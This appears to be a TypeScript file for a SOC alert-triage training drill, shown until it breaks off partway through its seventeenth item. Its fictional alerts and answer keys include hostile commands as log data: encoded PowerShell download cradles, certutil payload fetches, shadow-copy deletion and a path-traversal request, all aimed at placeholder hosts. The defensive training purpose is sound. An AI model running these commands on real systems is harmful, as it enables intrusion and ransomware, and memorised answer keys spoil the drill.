// Triage drill — quick-fire Tier 1 alert classification.
//
// Each alert is a single detection as it lands in the SOC queue: the raw
// fields, any enrichment the SIEM attached, and the answer key a competent
// Tier 1 analyst would reach. The drill grades three calls per alert:
//   verdict (50) · severity (20, half credit one step off) · ATT&CK technique (30)
//
// Everything here is fictional and lives in Kestrel Dynamics' world. External
// infrastructure uses documentation ranges only (RFC 5737: 192.0.2.0/24,
// 198.51.100.0/24, 203.0.113.0/24) and example.com / .net / .org names, so no
// indicator in this file points at anything real.

import { ENDPOINT_ALERTS } from './pack-endpoint';
import { NETWORK_ALERTS } from './pack-network';
import { EMAIL_ALERTS } from './pack-email';
import { IDENTITY_ALERTS } from './pack-identity';
import { CLOUD_ALERTS } from './pack-cloud';
import generated from './attack.generated.json';

export type DrillVerdict = 'true_positive' | 'benign_true_positive' | 'false_positive';
export type DrillSeverity = 'informational' | 'low' | 'medium' | 'high' | 'critical';
export type DrillCategory = 'endpoint' | 'network' | 'email' | 'identity' | 'cloud';
export type DrillDifficulty = 1 | 2 | 3;

export const VERDICTS: { id: DrillVerdict; label: string; hint: string }[] = [
  { id: 'true_positive', label: 'True positive', hint: 'Real malicious or unauthorized activity.' },
  { id: 'benign_true_positive', label: 'Benign true positive', hint: 'The rule saw exactly what it looks for, but the activity is authorized or expected.' },
  { id: 'false_positive', label: 'False positive', hint: 'The rule fired, but the behaviour it hunts for did not happen.' },
];

export const SEVERITIES: DrillSeverity[] = ['informational', 'low', 'medium', 'high', 'critical'];

export const CATEGORIES: { id: DrillCategory; label: string }[] = [
  { id: 'endpoint', label: 'Endpoint & Windows' },
  { id: 'network', label: 'Network, DNS & proxy' },
  { id: 'email', label: 'Email' },
  { id: 'identity', label: 'Identity & cloud' },
  { id: 'cloud', label: 'Cloud & Kubernetes' },
];

export const DIFFICULTY_LABEL: Record<DrillDifficulty, string> = { 1: 'Easy', 2: 'Medium', 3: 'Hard' };

/** Technique names, tactics and the ATT&CK release come from MITRE's live
 *  Enterprise STIX bundle, reduced at build time by `npm run sync:attack`
 *  (scripts/sync-attack.ts). The app itself never fetches it. */
const GENERATED = generated as {
  attack_version: string;
  generated_at: string;
  techniques: Record<string, { name: string; tactics: string[]; revoked?: boolean; revoked_by?: string }>;
};

/** The whole generated table (current and revoked techniques), for the validator. */
export const ATTACK_TECHNIQUES = GENERATED.techniques;
export const ATTACK_GENERATED_AT: string = GENERATED.generated_at;

/** ATT&CK Enterprise release the generated technique table was built from. */
export const ATTACK_VERSION: string = GENERATED.attack_version;

/** Every technique ID the drill offers as an answer option. This list is the
 *  only hand-maintained part: names are looked up in the generated table, and
 *  `npm run validate:drill` fails if an ID here is unknown or revoked. */
export const DRILL_TECHNIQUES: string[] = [
  'T1003.001', 'T1003.002', 'T1003.003', 'T1003.006', 'T1008', 'T1012', 'T1018', 'T1020',
  'T1021.001', 'T1021.002', 'T1021.004', 'T1027', 'T1027.006', 'T1027.013', 'T1030', 'T1036.001',
  'T1036.005', 'T1036.007', 'T1040', 'T1041', 'T1046', 'T1047', 'T1048.003', 'T1053.003',
  'T1053.005', 'T1055', 'T1059', 'T1059.001', 'T1059.004', 'T1059.005', 'T1069.002', 'T1071.001',
  'T1071.002', 'T1071.004', 'T1078.001', 'T1078.002', 'T1078.003', 'T1078.004', 'T1087.002', 'T1090.002',
  'T1090.003', 'T1095', 'T1098', 'T1098.001', 'T1098.002', 'T1098.003', 'T1098.004', 'T1098.005',
  'T1098.007', 'T1102', 'T1105', 'T1110.001', 'T1110.003', 'T1110.004', 'T1111', 'T1112',
  'T1114.003', 'T1133', 'T1134.001', 'T1135', 'T1136.001', 'T1136.002', 'T1136.003', 'T1140',
  'T1176.001', 'T1189', 'T1190', 'T1197', 'T1203', 'T1204.001', 'T1204.002', 'T1204.003',
  'T1207', 'T1210', 'T1218', 'T1218.005', 'T1218.010', 'T1218.011', 'T1219', 'T1219.002',
  'T1482', 'T1484.001', 'T1484.002', 'T1485', 'T1486', 'T1490', 'T1491.001', 'T1496.001',
  'T1505.003', 'T1528', 'T1530', 'T1531', 'T1534', 'T1535', 'T1537', 'T1539',
  'T1543.001', 'T1543.002', 'T1543.003', 'T1543.004', 'T1546.003', 'T1547.001', 'T1548.002', 'T1548.003',
  'T1550.001', 'T1550.002', 'T1550.003', 'T1550.004', 'T1552.001', 'T1552.002', 'T1553.005', 'T1555',
  'T1555.003', 'T1556.006', 'T1556.007', 'T1558.001', 'T1558.002', 'T1558.003', 'T1558.004', 'T1560.001',
  'T1563.002', 'T1564.012', 'T1566.001', 'T1566.002', 'T1566.003', 'T1567.002', 'T1568.002', 'T1569.002',
  'T1571', 'T1572', 'T1573.002', 'T1574.001', 'T1574.008', 'T1578.002', 'T1583.001', 'T1586.002',
  'T1606.002', 'T1609', 'T1610', 'T1611', 'T1613', 'T1619', 'T1621', 'T1684.001',
  'T1684.002', 'T1685', 'T1685.001', 'T1685.002', 'T1685.005', 'T1686.001', 'T1686.003',
  // cloud & Kubernetes pack
  'T1087.004', 'T1098.006', 'T1525', 'T1552.005', 'T1578.001', 'T1580',
];

/** MITRE ATT&CK (Enterprise) names for every technique the drill offers. */
export const ATTACK: Record<string, string> = Object.fromEntries(
  DRILL_TECHNIQUES.flatMap((id) => (GENERATED.techniques[id] ? [[id, GENERATED.techniques[id].name]] : [])),
);

export interface DrillAlert {
  id: string;
  title: string;
  /** Which product / log raised it, e.g. "Sysmon · Event ID 1". */
  source: string;
  category: DrillCategory;
  difficulty: DrillDifficulty;
  time: string;
  /** Raw log fields, shown verbatim in a monospace block. */
  fields: [string, string][];
  /** Enrichment the SIEM or the asset inventory attached to the alert. */
  context?: string[];
  answer: { verdict: DrillVerdict; severity: DrillSeverity; technique: string };
  /** Four ATT&CK IDs to choose from; must include answer.technique. */
  options: string[];
  /** Other IDs in `options` that also earn full technique credit (rare). */
  alsoAccept?: string[];
  /** The facts that decide the verdict. */
  evidence: string[];
  /** What a Tier 1 analyst does next. */
  nextStep: string;
  /** The teaching point, a few sentences. */
  explain: string;
}

const CORE_ALERTS: DrillAlert[] = [
  // ───────────────────────── Endpoint & Windows ─────────────────────────
  {
    id: 'td-01',
    title: 'Office application spawned encoded PowerShell',
    source: 'Sysmon · Event ID 1 (Process Create)',
    category: 'endpoint', difficulty: 1, time: '2026-09-15 08:41:07',
    fields: [
      ['Computer', 'DEN-LT-1041.kestrel.local'],
      ['User', 'KESTREL\\jmorales'],
      ['ParentImage', 'C:\\Program Files\\Microsoft Office\\root\\Office16\\WINWORD.EXE'],
      ['ParentCommandLine', '"WINWORD.EXE" /n "C:\\Users\\jmorales\\Downloads\\Remittance_0915.docm"'],
      ['Image', 'C:\\Windows\\System32\\WindowsPowerShell\\v1.0\\powershell.exe'],
      ['CommandLine', 'powershell.exe -nop -w hidden -enc SQBFAFgAIAAoAE4AZQB3AC0ATwBiAGoAZQBjAHQAIABOAGUAdAAuAFcAZQBiAEMAbABpAGUAbgB0ACkALgBEAG8AdwBuAGwAbwBhAGQAUwB0AHIAaQBuAGcAKAAnAGgAdAB0AHAAOgAvAC8AMgAwADMALgAwAC4AMQAxADMALgA4ADAALwBhAC4AcABzADEAJwApAA=='],
      ['IntegrityLevel', 'Medium'],
    ],
    context: ['Sysmon Event ID 3 two seconds later: powershell.exe → 203.0.113.80:80'],
    answer: { verdict: 'true_positive', severity: 'high', technique: 'T1059.001' },
    options: ['T1059.001', 'T1218.011', 'T1053.005', 'T1547.001'],
    evidence: [
      'Word opened a macro-enabled .docm from Downloads and spawned PowerShell. Word has no business launching a shell.',
      '-nop -w hidden -enc hides the window and the command. Decoded (UTF-16LE): IEX (New-Object Net.WebClient).DownloadString(\'http://203.0.113.80/a.ps1\').',
      'The script is pulled from a bare IP over plain HTTP and run in memory, and the network event confirms the connection.',
    ],
    nextStep: 'Contain DEN-LT-1041 in the EDR, pull the .docm and its email, find every other recipient, and block 203.0.113.80 at the proxy and firewall.',
    explain: 'Office → PowerShell with an encoded download cradle is the classic macro dropper. The detection fires on PowerShell execution, so T1059.001 is the technique; the phishing email that delivered it would be T1566.001. Always decode -enc blobs: they are Base64 of UTF-16LE text.',
  },
  {
    id: 'td-02',
    title: 'Unsigned process opened a handle to LSASS',
    source: 'Sysmon · Event ID 10 (Process Access)',
    category: 'endpoint', difficulty: 2, time: '2026-09-15 02:17:44',
    fields: [
      ['Computer', 'DEN-LT-1060.kestrel.local'],
      ['SourceImage', 'C:\\Users\\Public\\svch0st.exe'],
      ['SourceUser', 'KESTREL\\ewright'],
      ['TargetImage', 'C:\\Windows\\System32\\lsass.exe'],
      ['GrantedAccess', '0x1010'],
      ['CallTrace', 'C:\\Windows\\SYSTEM32\\ntdll.dll+9d1e4|C:\\Windows\\System32\\KERNELBASE.dll+2c13e|UNKNOWN(00007FF6A1B21F33)'],
      ['Signed', 'false'],
    ],
    context: ['File first seen on host 01:58. Hash not found in internal allowlist.'],
    answer: { verdict: 'true_positive', severity: 'critical', technique: 'T1003.001' },
    options: ['T1003.001', 'T1055', 'T1036.005', 'T1555'],
    evidence: [
      '"svch0st.exe" (zero, not o) running from C:\\Users\\Public is a fake system binary; the real svchost.exe lives in System32 and is signed.',
      'GrantedAccess 0x1010 (PROCESS_VM_READ | PROCESS_QUERY_LIMITED_INFORMATION) is the access mask credential dumpers such as Mimikatz request to read LSASS memory.',
      'An UNKNOWN module in the call trace means code running from memory that is not backed by a file on disk.',
    ],
    nextStep: 'Contain the host now, escalate to Tier 2 / IR, treat every credential cached on DEN-LT-1060 as stolen, and hunt for those accounts logging on elsewhere.',
    explain: 'Reading LSASS memory is how attackers harvest NTLM hashes and Kerberos tickets. The masquerading name is a supporting clue (T1036.005), but the behaviour the alert caught is the LSASS read: T1003.001. Credential theft on a live host is critical because it precedes lateral movement.',
  },
  {
    id: 'td-03',
    title: 'Volume shadow copies deleted',
    source: 'Halberd EDR · Behavioural detection',
    category: 'endpoint', difficulty: 1, time: '2026-09-15 03:02:19',
    fields: [
      ['host', 'DEN-FS01'],
      ['user', 'KESTREL\\svc_backup'],
      ['process', 'C:\\Windows\\System32\\vssadmin.exe'],
      ['command_line', 'vssadmin.exe delete shadows /all /quiet'],
      ['parent', 'C:\\Windows\\System32\\cmd.exe /c C:\\ProgramData\\upd\\update.exe -run'],
      ['grandparent', 'C:\\ProgramData\\upd\\update.exe'],
      ['also_seen', 'wmic.exe shadowcopy delete; bcdedit /set {default} recoveryenabled No'],
    ],
    context: ['Change calendar: no maintenance scheduled for DEN-FS01 this week.', 'DEN-BKP01 nightly job for DEN-FS01 completed 01:00 using its own snapshots, not VSS deletion.'],
    answer: { verdict: 'true_positive', severity: 'critical', technique: 'T1490' },
    options: ['T1490', 'T1486', 'T1485', 'T1685'],
    evidence: [
      'Deleting all shadow copies, disabling boot recovery and wiping them again via WMI is a ransomware pre-encryption checklist.',
      'The chain starts from an unknown update.exe in C:\\ProgramData, not from backup software.',
      'It runs as svc_backup on the file server at 03:00 with no change ticket, so that service account is probably compromised.',
    ],
    nextStep: 'Escalate as a major incident immediately, contain DEN-FS01, disable svc_backup, and check shares for encrypted files and ransom notes.',
    explain: 'T1490 Inhibit System Recovery is the step before T1486 (encryption). Catching it here can be the difference between a contained incident and a company-wide outage. Note that a privileged service account doing it is a reason for more alarm, not less.',
  },
  {
    id: 'td-04',
    title: 'Scheduled task created to run hidden PowerShell',
    source: 'Windows Security · Event ID 4698',
    category: 'endpoint', difficulty: 2, time: '2026-09-15 10:22:51',
    fields: [
      ['Computer', 'DEN-LT-1050.kestrel.local'],
      ['SubjectUserName', 'sturner'],
      ['TaskName', '\\Microsoft\\Windows\\SyncCheck'],
      ['Triggers', 'LogonTrigger (any user); TimeTrigger repeat PT15M'],
      ['RunLevel', 'HighestAvailable'],
      ['Command', 'powershell.exe'],
      ['Arguments', '-w hidden -c "iex(irm https://cdn-sync.example.net/s)"'],
    ],
    context: ['sturner is an HR Business Partner, not in IT-Admins.', 'Microsoft does not ship a task called SyncCheck.'],
    answer: { verdict: 'true_positive', severity: 'high', technique: 'T1053.005' },
    options: ['T1053.005', 'T1547.001', 'T1543.003', 'T1136.001'],
    evidence: [
      'A task hidden under \\Microsoft\\Windows\\ to look like a system task, created by an HR user.',
      'It re-runs every 15 minutes and at every logon, and each run fetches and executes remote code.',
      'cdn-sync.example.net has no business relationship with Kestrel.',
    ],
    nextStep: 'Contain DEN-LT-1050, export the task XML, find what created it (process tree around 10:22), and block the domain.',
    explain: 'Scheduled tasks are one of the most common persistence methods because they survive reboots and can run with high privilege. The technique is T1053.005; the PowerShell it runs is a second technique (T1059.001) you would add in the case notes.',
  },
  {
    id: 'td-05',
    title: 'PsExec service installed on file server',
    source: 'Windows System · Event ID 7045',
    category: 'endpoint', difficulty: 1, time: '2026-09-15 19:06:12',
    fields: [
      ['Computer', 'DEN-FS01.kestrel.local'],
      ['ServiceName', 'PSEXESVC'],
      ['ImagePath', '%SystemRoot%\\PSEXESVC.exe'],
      ['ServiceType', 'user mode service'],
      ['StartType', 'demand start'],
      ['AccountName', 'LocalSystem'],
      ['Related 4624', 'Logon Type 3 · KESTREL\\mreyes from 10.10.20.121 (DEN-LT-1021)'],
    ],
    context: ['Change CHG-2318 (approved): "Patch FS01 SMB stack, 19:00–21:00, owner M. Reyes".', 'mreyes is a Systems Administrator in Server Admins.'],
    answer: { verdict: 'benign_true_positive', severity: 'informational', technique: 'T1569.002' },
    options: ['T1569.002', 'T1053.005', 'T1547.001', 'T1047'],
    evidence: [
      'The account, source laptop and time all match an approved change ticket.',
      'mreyes is a server admin, so remote admin on FS01 is part of the job.',
      'No other suspicious activity around the logon.',
    ],
    nextStep: 'Confirm the ticket covers this server and window, note it in the case, close as benign true positive. Suggest the detection engineer tune out approved change windows for Server Admins.',
    explain: 'The rule worked: PsExec really did install a service and run commands remotely, which is how attackers move laterally too. What makes it benign is authorization, which you prove with the change ticket, not with a feeling that the admin is trustworthy. The technique is T1569.002 Service Execution.',
  },
  {
    id: 'td-06',
    title: 'Possible credential dumping: ProcDump full memory dump',
    source: 'Halberd EDR · Custom IOA "procdump -ma"',
    category: 'endpoint', difficulty: 2, time: '2026-09-15 14:35:20',
    fields: [
      ['host', 'DEN-APP01'],
      ['user', 'KESTREL\\mreyes'],
      ['process', 'C:\\Tools\\Sysinternals\\procdump64.exe'],
      ['command_line', 'procdump64.exe -ma 4128 D:\\dumps\\w3wp_erp_hang.dmp'],
      ['target_pid', '4128 (w3wp.exe, AppPool "KestrelERP")'],
      ['rule_logic', 'process_name = procdump* AND command_line CONTAINS "-ma"'],
    ],
    context: ['Ticket INC-77120: "ERP hangs at month-end close, vendor asked for a w3wp memory dump" (assigned to mreyes).'],
    answer: { verdict: 'false_positive', severity: 'informational', technique: 'T1003.001' },
    options: ['T1003.001', 'T1055', 'T1505.003', 'T1555'],
    evidence: [
      'The dumped process is PID 4128, w3wp.exe (the ERP web worker), not lsass.exe.',
      'The rule only checks for "procdump" and "-ma", so it fires on any full dump of any process.',
      'There is a matching ticket where the vendor asked for this exact dump.',
    ],
    nextStep: 'Close as false positive with the ticket reference, and ask detection engineering to add "target process is lsass.exe" to the rule.',
    explain: 'The rule is meant to catch LSASS dumping (T1003.001), but this run never touched LSASS, so the behaviour the rule hunts for did not happen: false positive, not benign true positive. Reading the target of the action rather than just the tool name is the core skill here.',
  },
  {
    id: 'td-07',
    title: 'Run key added by script from Downloads',
    source: 'Sysmon · Event ID 13 (Registry value set)',
    category: 'endpoint', difficulty: 1, time: '2026-09-15 11:48:03',
    fields: [
      ['Computer', 'DEN-LT-1070.kestrel.local'],
      ['User', 'KESTREL\\jwebb'],
      ['Image', 'C:\\Windows\\System32\\wscript.exe'],
      ['ProcessCommandLine', 'wscript.exe "C:\\Users\\jwebb\\Downloads\\Invoice_8812.pdf.js"'],
      ['TargetObject', 'HKCU\\Software\\Microsoft\\Windows\\CurrentVersion\\Run\\OneDriveUpdate'],
      ['Details', 'C:\\Users\\jwebb\\AppData\\Roaming\\odu\\odupd.exe'],
    ],
    context: ['odupd.exe: unsigned, first seen on this host 11:47.'],
    answer: { verdict: 'true_positive', severity: 'high', technique: 'T1547.001' },
    options: ['T1547.001', 'T1053.005', 'T1546.003', 'T1543.003'],
    evidence: [
      '"Invoice_8812.pdf.js" is a JavaScript file pretending to be a PDF, run by the Windows Script Host.',
      'It wrote a Run key named to look like OneDrive, pointing at an unsigned binary in a made-up AppData folder.',
      'Real OneDrive updates are run by signed binaries in the OneDrive install folder, not via a value called OneDriveUpdate.',
    ],
    nextStep: 'Contain DEN-LT-1070, collect odupd.exe and the .js file, delete the Run value after collection, and check what odupd.exe has already connected to.',
    explain: 'Run keys launch a program every time the user logs on: textbook persistence, T1547.001. The double extension is T1036.007 and the user opening it is T1204.002, both worth noting, but the event that fired is the registry write.',
  },
  {
    id: 'td-08',
    title: 'PowerShell download cradle on workstation',
    source: 'Halberd EDR · "PowerShell Net.WebClient download"',
    category: 'endpoint', difficulty: 2, time: '2026-09-15 06:10:33',
    fields: [
      ['host', 'DEN-WS-2011'],
      ['user', 'NT AUTHORITY\\SYSTEM'],
      ['parent', 'C:\\Windows\\CCM\\CcmExec.exe'],
      ['command_line', 'powershell.exe -ExecutionPolicy AllSigned -File C:\\Windows\\ccmcache\\4f\\Install-CADPlugin.ps1'],
      ['script_block', '(New-Object Net.WebClient).DownloadFile(\'https://swrepo.kestrel.local/cad/plugin-2.4.msi\', $msi)'],
      ['script_signer', 'CN=Kestrel Dynamics IT Code Signing'],
    ],
    context: ['Software deployment "SOLIDWORKS plugin 2.4" targeted at the CAD Users collection, 06:00 window.', 'obennett (DEN-WS-2011) is in CAD Users.'],
    answer: { verdict: 'benign_true_positive', severity: 'informational', technique: 'T1059.001' },
    options: ['T1059.001', 'T1105', 'T1027', 'T1218.010'],
    evidence: [
      'Launched by CcmExec.exe, the Configuration Manager client, which is how IT pushes software.',
      'The script is signed with Kestrel\'s own code-signing cert and run under AllSigned policy.',
      'It downloads from the internal software repository during the scheduled deployment, to a host in the targeted collection.',
    ],
    nextStep: 'Close as benign true positive and suggest excluding signed scripts launched by CcmExec.exe from this rule.',
    explain: 'Compare with the Office macro alert: same technique (T1059.001) and the same "download cradle" pattern, opposite answer. Context decides it: parent process, signer, destination and change schedule. Detection rules see behaviour; analysts supply intent.',
  },
  {
    id: 'td-09',
    title: 'Certutil used to download an executable',
    source: 'Sysmon · Event ID 1 (Process Create)',
    category: 'endpoint', difficulty: 2, time: '2026-09-15 13:15:40',
    fields: [
      ['Computer', 'WIC-WS-3002.kestrel.local'],
      ['User', 'KESTREL\\mjohnson'],
      ['ParentImage', 'C:\\Windows\\System32\\cmd.exe'],
      ['ParentCommandLine', 'cmd.exe /c "C:\\Users\\mjohnson\\AppData\\Local\\Temp\\x7.bat"'],
      ['Image', 'C:\\Windows\\System32\\certutil.exe'],
      ['CommandLine', 'certutil.exe -urlcache -split -f http://198.51.100.17/p.txt C:\\ProgramData\\p.exe'],
    ],
    context: ['Sysmon Event ID 11: C:\\ProgramData\\p.exe created (MZ header, unsigned).'],
    answer: { verdict: 'true_positive', severity: 'high', technique: 'T1105' },
    options: ['T1105', 'T1140', 'T1218.010', 'T1027'],
    evidence: [
      'certutil is a certificate tool; using -urlcache -f to fetch a file is a well-known living-off-the-land trick.',
      'A file named .txt is saved as .exe and turns out to be a Windows executable.',
      'It is run from a batch file in a Temp folder on a plant-floor machinist\'s workstation.',
    ],
    nextStep: 'Contain WIC-WS-3002, collect p.exe and x7.bat, block 198.51.100.17, and work out how x7.bat got there.',
    explain: 'Bringing attacker tools onto a host is T1105 Ingress Tool Transfer. If the command had been certutil -decode on a Base64 blob already on disk, that would be T1140 instead, so read the switches.',
  },
  {
    id: 'td-10',
    title: 'Security event log cleared on ERP server',
    source: 'Windows Security · Event ID 1102',
    category: 'endpoint', difficulty: 1, time: '2026-09-15 02:44:09',
    fields: [
      ['Computer', 'DEN-APP01.kestrel.local'],
      ['EventID', '1102 — The audit log was cleared'],
      ['SubjectUserName', 'svc_backup'],
      ['SubjectLogonId', '0x3E8A21F'],
      ['Preceding 4624', 'Logon Type 10 (RemoteInteractive) · svc_backup from 10.10.20.42 at 02:31'],
    ],
    context: ['svc_backup is a non-interactive service account; it has never had an RDP logon in 90 days of history.', '10.10.20.42 is DEN-LT-1042, Bhavik Patel\'s laptop (Senior Accountant).'],
    answer: { verdict: 'true_positive', severity: 'high', technique: 'T1685.005' },
    options: ['T1685.005', 'T1685.001', 'T1685', 'T1485'],
    evidence: [
      'A service account logged on over RDP, which it never does, from an accountant\'s laptop at 2:30 AM.',
      'Thirteen minutes later the Security log was wiped, destroying the record of what it did.',
      'Nobody had a reason or a ticket to clear logs.',
    ],
    nextStep: 'Escalate, reset svc_backup, contain DEN-LT-1042, and pull DEN-APP01\'s logs from the SIEM, which still holds the forwarded copies.',
    explain: 'Clearing logs is anti-forensics: T1685.005 in current ATT&CK. Older versions, and a lot of SIEM content you will meet on the job, still call it T1070.001. Turning logging off so new events are never written would be T1685.001. Event 1102 itself is almost never benign outside a documented rebuild, and it is a strong signal that something worse happened just before it.',
  },

  // ───────────────────────── Network, DNS & proxy ─────────────────────────
  {
    id: 'td-11',
    title: 'Possible DNS tunnelling: high-volume TXT queries',
    source: 'DNS analytics · Long-subdomain / TXT volume',
    category: 'network', difficulty: 2, time: '2026-09-15 15:30:00',
    fields: [
      ['src_host', 'DEN-WS-2010 (10.10.21.10)'],
      ['window', '30 min'],
      ['query_type', 'TXT (4,812 queries)'],
      ['unique_subdomains', '4,790'],
      ['avg_label_length', '52 chars'],
      ['sample_query', 'nbswy3dpeb3w64tmmqqgk3dmn5xgk3tf.t1.data-sync.example.net'],
      ['resolver', '10.10.10.5 (DEN-DC01) → forwarded to authoritative NS for data-sync.example.net'],
    ],
    context: ['data-sync.example.net registered 6 days ago.', 'No other Kestrel host queries this domain.'],
    answer: { verdict: 'true_positive', severity: 'high', technique: 'T1071.004' },
    options: ['T1071.004', 'T1568.002', 'T1095', 'T1046'],
    evidence: [
      'Thousands of TXT queries, nearly every one to a never-repeated subdomain: data encoded into DNS names.',
      'The sample label is Base32 (letters a–z and digits 2–7 only).',
      'One engineering workstation talking to a 6-day-old domain no one else uses.',
    ],
    nextStep: 'Sinkhole or block data-sync.example.net, contain DEN-WS-2010, and find the process making the queries in the EDR.',
    explain: 'DNS tunnelling hides C2 or data in DNS queries, which often slip through firewalls because every host must resolve names. That is T1071.004. A DGA (T1568.002) is different: many random domain names looked up to find a C2 server, not many subdomains of one domain carrying data.',
  },
  {
    id: 'td-12',
    title: 'High-entropy domain names resolved by many hosts',
    source: 'DNS analytics · Possible DGA',
    category: 'network', difficulty: 2, time: '2026-09-15 09:05:00',
    fields: [
      ['src_hosts', '214 distinct internal hosts'],
      ['window', '1 h'],
      ['sample_queries', 'img-7f3a9c2e1b.cdn.example.com, img-0d94be71aa.cdn.example.com, js-c41f08d2e9.cdn.example.com'],
      ['rcode', 'NOERROR (100%)'],
      ['parent_domain_age', '9 years'],
      ['requesting_process', 'chrome.exe, msedge.exe'],
    ],
    context: ['cdn.example.com is the content network behind the Kestrel intranet and the WorkSuite portal (asset owner: Web team).'],
    answer: { verdict: 'false_positive', severity: 'informational', technique: 'T1568.002' },
    options: ['T1568.002', 'T1071.004', 'T1583.001', 'T1189'],
    evidence: [
      'The random-looking part is a content hash on CDN asset names, all under one long-established parent domain.',
      'Every lookup succeeds (NOERROR); DGA traffic usually produces lots of NXDOMAIN because most generated names are not registered.',
      'The requests come from browsers on hundreds of hosts, which matches normal web browsing, not one infected machine.',
    ],
    nextStep: 'Close as false positive and ask for cdn.example.com to be added to the DGA model\'s allowlist.',
    explain: 'Entropy-based DGA detections are noisy because CDNs and cloud services generate random-looking hostnames. Check the parent domain\'s age, the response codes and how many hosts are involved before you call it.',
  },
  {
    id: 'td-13',
    title: 'Internal SYN scan across user subnets',
    source: 'Suricata IDS · ET SCAN Potential SSH/RDP/SMB scan',
    category: 'network', difficulty: 1, time: '2026-09-15 01:12:30',
    fields: [
      ['src_ip', '10.10.10.70'],
      ['dest', '10.10.20.0/24, 10.10.21.0/24, 10.20.10.0/24'],
      ['dest_ports', '1–1024, 3389, 5985, 8080'],
      ['flags', 'SYN only'],
      ['rate', '~2,300 packets/sec for 41 min'],
      ['http_probes', 'Nessus plugin markers in HTTP requests'],
    ],
    context: ['10.10.10.70 = scanner appliance, service account svc_scanner (Security team).', 'Change CHG-2291: weekly authenticated vulnerability scan, Tuesdays 01:00–03:00.'],
    answer: { verdict: 'benign_true_positive', severity: 'informational', technique: 'T1046' },
    options: ['T1046', 'T1018', 'T1040', 'T1133'],
    evidence: [
      'The source is the company\'s own vulnerability scanner, during its approved weekly window.',
      'The Nessus markers in the probes match the tool on that appliance.',
      'The scope is the normal internal subnets, nothing unusual.',
    ],
    nextStep: 'Verify the scanner IP and the change window, close as benign true positive, and suppress this signature for 10.10.10.70 during the window.',
    explain: 'Internal port scanning is T1046 Network Service Discovery. Scanning from outside before an attack (T1595) is reconnaissance, a different tactic. The same alert from a user laptop would be a serious true positive, so always check what the source asset is.',
  },
  {
    id: 'td-14',
    title: 'Path traversal exploit attempt against public web server',
    source: 'Suricata IDS · ET EXPLOIT Apache HTTP Server Path Traversal (CVE-2021-41773)',
    category: 'network', difficulty: 3, time: '2026-09-15 04:51:02',
    fields: [
      ['src_ip', '192.0.2.211'],
      ['dest', 'DEN-WEB01 (DMZ) :443'],
      ['http_request', 'GET /cgi-bin/.%2e/.%2e/.%2e/.%2e/etc/passwd HTTP/1.1'],
      ['http_status', '404'],
      ['response_bytes', '162'],
      ['server_header', 'nginx'],
      ['other_requests_same_src', '312 requests in 6 min to /wp-login.php, /.env, /phpmyadmin/, /cgi-bin/…'],
    ],
    context: ['DEN-WEB01 runs nginx; Apache is not installed.', '192.0.2.211 appears on a commodity scanner blocklist.'],
    answer: { verdict: 'true_positive', severity: 'low', technique: 'T1190' },
    options: ['T1190', 'T1189', 'T1203', 'T1505.003'],
    evidence: [
      'The request is a real exploit attempt with hostile intent, so the signature fired correctly.',
      'The server is nginx, not the vulnerable Apache version, and answered 404 with a tiny body: the exploit failed.',
      'The source is spraying hundreds of generic paths, which is opportunistic internet scanning, not a targeted attack.',
    ],
    nextStep: 'Confirm no 200 responses from this source, block or rate-limit 192.0.2.211 at the WAF, document and close.',
    explain: 'A failed attack is still an attack: verdict true positive. Severity is low because there was no impact and the target is not vulnerable. Calling this a false positive is a common beginner mistake: FP means the detection was wrong, not that the attacker failed.',
  },
  {
    id: 'td-15',
    title: 'Large upload to personal cloud storage',
    source: 'Web proxy · DLP volume threshold',
    category: 'network', difficulty: 1, time: '2026-09-15 22:47:15',
    fields: [
      ['user', 'nfoster'],
      ['src_host', 'DEN-WS-2010 (10.10.21.10)'],
      ['url', 'https://upload.files-share.example.org/v2/upload'],
      ['category', 'Personal Storage'],
      ['method', 'POST'],
      ['bytes_out', '4.2 GB over 38 min'],
      ['user_agent', 'rclone/v1.66.0'],
      ['source_path_hint', '\\\\DEN-FS01\\Engineering\\Programs\\'],
    ],
    context: ['HR flag: nfoster resigned, last working day 2026-09-18.', 'Personal storage uploads are blocked by policy; this one went through an uncategorized subdomain.'],
    answer: { verdict: 'true_positive', severity: 'high', technique: 'T1567.002' },
    options: ['T1567.002', 'T1537', 'T1041', 'T1048.003'],
    evidence: [
      '4 GB of engineering program files leaving for a personal file-sharing site, at night.',
      'rclone is a command-line sync tool, not a browser: someone deliberately set this up.',
      'The user resigned and leaves in three days.',
    ],
    nextStep: 'Escalate to Tier 2 and the insider-risk process (HR and Legal), block the destination, and preserve proxy and file-server logs. Do not contact the user yourself.',
    explain: 'Exfiltration to a cloud storage service is T1567.002. T1537 is moving data between cloud accounts inside a cloud provider, which this is not. Insider cases need HR and Legal involved before anyone speaks to the employee.',
  },
  {
    id: 'td-16',
    title: 'Periodic beaconing to rare external IP',
    source: 'Network analytics · Beacon detection',
    category: 'network', difficulty: 3, time: '2026-09-15 07:00:00',
    fields: [
      ['src_host', 'DEN-LT-1051 (10.10.20.51)'],
      ['dest', '192.0.2.66:443'],
      ['tls_sni', 'update.example.org'],
      ['tls_cert', 'self-signed, CN=update.example.org, issued 3 days ago'],
      ['interval', '60 s ± 2 s jitter, 18 h'],
      ['connections', '1,083'],
      ['bytes_per_session', '~540 out / ~220 in'],
      ['prevalence', '1 of 1,140 Kestrel hosts'],
    ],
    context: ['DEN-LT-1051 belongs to dkim (Recruiter).'],
    answer: { verdict: 'true_positive', severity: 'high', technique: 'T1071.001' },
    options: ['T1071.001', 'T1571', 'T1102', 'T1008'],
    evidence: [
      'Clockwork check-ins every 60 seconds around the clock, including overnight; people do not browse like that, malware does.',
      'Tiny, near-identical sessions: the implant asking "any tasks for me?"',
      'Only one host in the company talks to it, using a fresh self-signed certificate.',
    ],
    nextStep: 'Contain DEN-LT-1051, find the beaconing process in the EDR, and block 192.0.2.66 and update.example.org everywhere.',
    explain: 'C2 over HTTPS is T1071.001 Web Protocols. It uses the normal port, so T1571 does not apply, and it talks to an attacker server, not a legitimate service like a cloud drive (T1102). Beaconing is caught by its rhythm and rarity, not by content.',
  },
  {
    id: 'td-17',
    title: 'SQL injection pattern in intranet search request',
    source: 'Suricata IDS · ET WEB_SERVER Possible SQL Injection SELECT FROM',
    category: 'network', difficulty: 1, time: '2026-09-15 10:03:27',
    fields: [
      ['src_ip', '10.10.20.124 (DEN-LT-1024)'],
      ['dest', 'kb.kestrel.local (10.10.10.45):443'],
      ['http_request', 'GET /search?q=select+from+where+example+splunk+query HTTP/1.1'],
      ['http_status', '200'],
      ['response_bytes', '18,442 (normal search results page)'],
      ['user', 'agrant'],
    ],
